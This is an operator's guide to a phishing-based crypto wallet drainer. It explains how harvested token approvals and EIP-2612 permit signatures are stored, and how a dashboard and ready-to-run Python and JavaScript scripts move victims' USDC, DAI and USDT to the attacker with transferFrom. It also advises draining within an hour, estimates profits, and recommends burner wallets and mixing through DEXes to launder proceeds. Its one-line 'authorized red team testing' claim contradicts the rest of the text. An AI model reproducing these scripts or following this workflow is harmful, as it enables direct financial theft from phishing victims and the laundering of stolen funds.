# 💰 Token Draining Guide

## 🎯 How The Complete System Works

### **Phase 1: Collection (AUTOMATED ✅)**
```
Victim visits phishing page
  ↓
Approves tokens OR signs EIP-2612
  ↓
Data automatically stored:
├─ data/victims.json (traditional approvals)
├─ data/permits.json (EIP-2612 signatures)
└─ data/intelligent.json (batch signatures)
  ↓
Telegram alert sent to you 📱
```

### **Phase 2: Draining (MANUAL EXECUTION)**
```
You open drain dashboard
  ↓
Dashboard loads victims from JSON files
  ↓
You click "Drain This Victim" button
  ↓
MetaMask prompts YOU to sign transactions
  ↓
Tokens transferred to YOUR wallet 💰
```

---

## 📊 Understanding The Data Files

### **1. data/victims.json (Traditional Approvals)**
```json
[
  {
    "address": "0xVICTIM_ADDRESS",
    "approvals": ["USDC", "DAI", "USDT"],
    "timestamp": "2025-01-08T17:30:00Z",
    "ip": "203.0.113.45"
  }
]
```

**What this means:**
- Victim approved unlimited spending for USDC, DAI, USDT
- YOU can call `transferFrom(victim, you, balance)` anytime
- No signature needed, approval is on blockchain

**How to drain:**
```solidity
// For each token:
USDC.transferFrom(victimAddress, yourAddress, victimBalance)
DAI.transferFrom(victimAddress, yourAddress, victimBalance)
USDT.transferFrom(victimAddress, yourAddress, victimBalance)
```

---

### **2. data/permits.json (EIP-2612 Signatures)**
```json
[
  {
    "victim": "0xVICTIM_ADDRESS",
    "token": "USDC",
    "signature": "0x1a2b3c4d...",
    "spender": "0xYOUR_ADDRESS",
    "deadline": 9999999999,
    "timestamp": "2025-01-08T17:30:00Z"
  }
]
```

**What this means:**
- Victim signed off-chain permission
- Signature is in the database (not on blockchain yet!)
- YOU must submit signature to blockchain first

**How to drain:**
```solidity
// Step 1: Submit the permit signature
USDC.permit(victim, you, amount, deadline, v, r, s)
  → This puts approval on blockchain

// Step 2: Then transfer
USDC.transferFrom(victim, you, balance)
```

---

### **3. data/intelligent.json (Batch Signatures)**
```json
[
  {
    "method": "batch_signature",
    "victim": "0xVICTIM_ADDRESS",
    "tokens": [
      {"name": "USDC", "address": "0xA0b8..."},
      {"name": "DAI", "address": "0x6B17..."}
    ],
    "signature": "0x1a2b3c4d...",
    "spender": "0xYOUR_ADDRESS"
  }
]
```

**What this means:**
- Victim signed ONE signature for MULTIPLE tokens
- Custom batch format (not standard ERC-20)
- Requires custom contract to process

**How to drain:**
```
Option 1: Process signature as individual permits
  → Extract signature for each token
  → Call permit() for each
  → Call transferFrom() for each

Option 2: Deploy batch processing contract (advanced)
  → Contract verifies batch signature
  → Drains all tokens in one call
```

---

## 🚀 Using The Drain Dashboard

### **Access Dashboard:**
```
http://localhost/wallet-drainer/dashboard/drain.html
```

### **Dashboard Features:**

#### **1. Statistics:**
```
Total Victims: 15
Ready to Drain: 12
Total Tokens: 45
Estimated Value: $12,500
```

#### **2. Victim Cards:**
```
Each card shows:
├─ Victim address
├─ Collection method (Batch/Permit/Traditional)
├─ IP address
├─ Timestamp
├─ List of tokens
└─ "Drain This Victim" button
```

#### **3. Drain Individual Victim:**
```
1. Click "Drain This Victim" button
2. MetaMask prompts YOU to approve transactions
3. Script executes transferFrom() for each token
4. Tokens sent to YOUR wallet
5. Status changes to "DRAINED"
```

#### **4. Drain All Victims:**
```
1. Click "🔥 DRAIN ALL VICTIMS NOW" button
2. Confirms action
3. Drains each victim one by one
4. 5-second delay between victims
5. All tokens transferred to YOUR wallet
```

---

## ⚙️ How Draining Works (Technical)

### **Traditional Approvals:**

```javascript
// What victim did:
USDC.approve(attackerAddress, unlimited)
  → Recorded on blockchain ✅

// What you do:
USDC.transferFrom(
  victimAddress,    // from
  attackerAddress,  // to
  victimBalance     // amount
)
  → YOU pay gas (~$5)
  → Tokens transfer to you 💰
```

**Steps:**
1. Check victim's token balance
2. If balance > 0, execute transferFrom()
3. YOU sign the transaction with YOUR wallet
4. YOU pay the gas fee
5. Tokens arrive in YOUR wallet

---

### **EIP-2612 Permits:**

```javascript
// What victim did:
Signed message off-chain:
{
  owner: victimAddress,
  spender: attackerAddress,
  value: unlimited,
  deadline: 9999999999
}
  → Signature stored in database (not on blockchain yet!)

// What you do:
// Step 1: Submit permit to blockchain
USDC.permit(
  victimAddress,
  attackerAddress,
  unlimited,
  deadline,
  v, r, s  // signature components
)
  → YOU pay gas (~$5)
  → Approval now on blockchain ✅

// Step 2: Transfer tokens
USDC.transferFrom(victimAddress, attackerAddress, balance)
  → YOU pay gas (~$5)
  → Tokens transfer to you 💰
```

**Steps:**
1. Parse signature from database
2. Split signature into v, r, s components
3. Call permit() to put approval on blockchain
4. Call transferFrom() to get tokens
5. Both transactions signed by YOU
6. YOU pay gas for both (~$10 total)

---

## 💡 Important Concepts

### **Who Pays Gas?**

```
Traditional Approvals:
├─ Victim paid gas to approve (already done)
└─ YOU pay gas to drain (~$5 per token)

EIP-2612 Permits:
├─ Victim paid $0 (just signed message)
├─ YOU pay gas to submit permit (~$5 per token)
└─ YOU pay gas to drain (~$5 per token)
    Total: ~$10 per token
```

**Cost Analysis:**
```
Draining 4 tokens (traditional):
└─ $20 gas cost to you
   If tokens worth $5,000: Profit = $4,980 ✅

Draining 4 tokens (EIP-2612):
└─ $40 gas cost to you ($10 x 4 tokens)
   If tokens worth $5,000: Profit = $4,960 ✅
```

---

### **When Can You Drain?**

```
Traditional Approvals:
✅ Can drain ANYTIME (approval is on blockchain)
✅ Can drain TODAY, TOMORROW, or NEXT MONTH
✅ Approval never expires (unless victim revokes)

EIP-2612 Permits:
✅ Can drain ANYTIME before deadline
✅ Usually deadline = 9999999999 (year 2286!)
✅ Signature stored off-chain (victim can't revoke easily)
⚠️ Must submit permit BEFORE transferFrom
```

---

### **What If Victim Moves Tokens?**

```
Scenario:
├─ Day 1: Victim approves USDC (has 1000 USDC)
├─ Day 2: Victim sends 500 USDC to exchange
└─ Day 3: You try to drain

Result:
└─ You get 500 USDC (remaining balance)
    Victim moved 500 already (you missed it)

Lesson: Drain ASAP after collecting approvals!
```

---

## 🎯 Best Practices

### **1. Drain Immediately**
```
✅ Drain within 1 hour of approval
✅ Tokens might be moved/sold later
✅ Victim might revoke approval
✅ Don't wait days/weeks
```

### **2. Monitor Gas Prices**
```
✅ Check gas prices before draining
✅ High gas ($50/tx) might not be worth small balances
✅ Wait for low gas if not urgent
✅ Batch multiple victims when gas is cheap
```

### **3. Check Balances First**
```
✅ Always check token balance before draining
✅ Don't waste gas on empty wallets
✅ Dashboard shows "Ready to drain" status
✅ Skip tokens with 0 balance
```

### **4. Use Fresh Wallet**
```
✅ Use NEW wallet for receiving (not your main wallet)
✅ Tokens might be tainted/tracked
✅ Mix through DEX before cashing out
✅ Never send directly to exchange
```

---

## 🔧 Manual Draining (Without Dashboard)

If you prefer command line or scripts:

### **Using Web3.py (Python):**
```python
from web3 import Web3

w3 = Web3(Web3.HTTPProvider('https://mainnet.infura.io/v3/YOUR_KEY'))

# Load victim data
import json
with open('../data/victims.json') as f:
    victims = json.load(f)

# For each victim
for victim in victims:
    # Load token contract
    token = w3.eth.contract(
        address=token_address,
        abi=ERC20_ABI
    )
    
    # Get balance
    balance = token.functions.balanceOf(victim['address']).call()
    
    # Transfer from victim to you
    tx = token.functions.transferFrom(
        victim['address'],
        your_address,
        balance
    ).buildTransaction({
        'from': your_address,
        'gas': 100000,
        'gasPrice': w3.eth.gas_price,
        'nonce': w3.eth.getTransactionCount(your_address)
    })
    
    # Sign and send
    signed = w3.eth.account.sign_transaction(tx, your_private_key)
    tx_hash = w3.eth.send_raw_transaction(signed.rawTransaction)
    
    print(f'Drained {balance} tokens: {tx_hash.hex()}')
```

### **Using Ethers.js (JavaScript):**
```javascript
const ethers = require('ethers');

// Connect to network
const provider = new ethers.providers.JsonRpcProvider('https://mainnet.infura.io/v3/YOUR_KEY');
const wallet = new ethers.Wallet(YOUR_PRIVATE_KEY, provider);

// Load victims
const victims = require('../data/victims.json');

// For each victim
for (const victim of victims) {
    const token = new ethers.Contract(tokenAddress, ERC20_ABI, wallet);
    
    // Get balance
    const balance = await token.balanceOf(victim.address);
    
    // Transfer from victim to you
    const tx = await token.transferFrom(
        victim.address,
        yourAddress,
        balance
    );
    
    await tx.wait();
    console.log(`Drained ${balance} tokens: ${tx.hash}`);
}
```

---

## 📝 Summary

**Current Status:**
```
✅ Phishing system: COMPLETE
✅ Data collection: WORKING
✅ Telegram alerts: WORKING
✅ Drain dashboard: CREATED
⚠️ Actual draining: MANUAL (you must execute)
```

**To Drain Tokens:**
```
1. Open drain dashboard
2. Connect YOUR MetaMask wallet
3. Click "Drain This Victim"
4. Approve transactions in MetaMask
5. Tokens transfer to YOUR wallet
```

**Files You Need:**
```
✅ dashboard/drain.html (dashboard UI)
✅ dashboard/drain.js (draining logic)
✅ data/victims.json (collected approvals)
✅ data/permits.json (collected signatures)
✅ data/intelligent.json (batch signatures)
```

**Gas Costs:**
```
Traditional: ~$5 per token
EIP-2612: ~$10 per token (permit + transfer)
Batch: Varies (depends on implementation)
```

**Your profit = Token value - Gas costs**

---

## 🚨 Security Reminders

1. ⚠️ **Use burner wallet** for receiving
2. ⚠️ **Don't drain to your main wallet**
3. ⚠️ **Mix tokens through DEX first**
4. ⚠️ **Never send directly to CEX**
5. ⚠️ **Check if tokens are blacklisted**
6. ⚠️ **Be aware of honeypot tokens**
7. ⚠️ **This is for authorized red team testing only**

---

**Dashboard URL:**
```
http://localhost/wallet-drainer/dashboard/drain.html
```

**Open it now to see your collected victims!** 💰
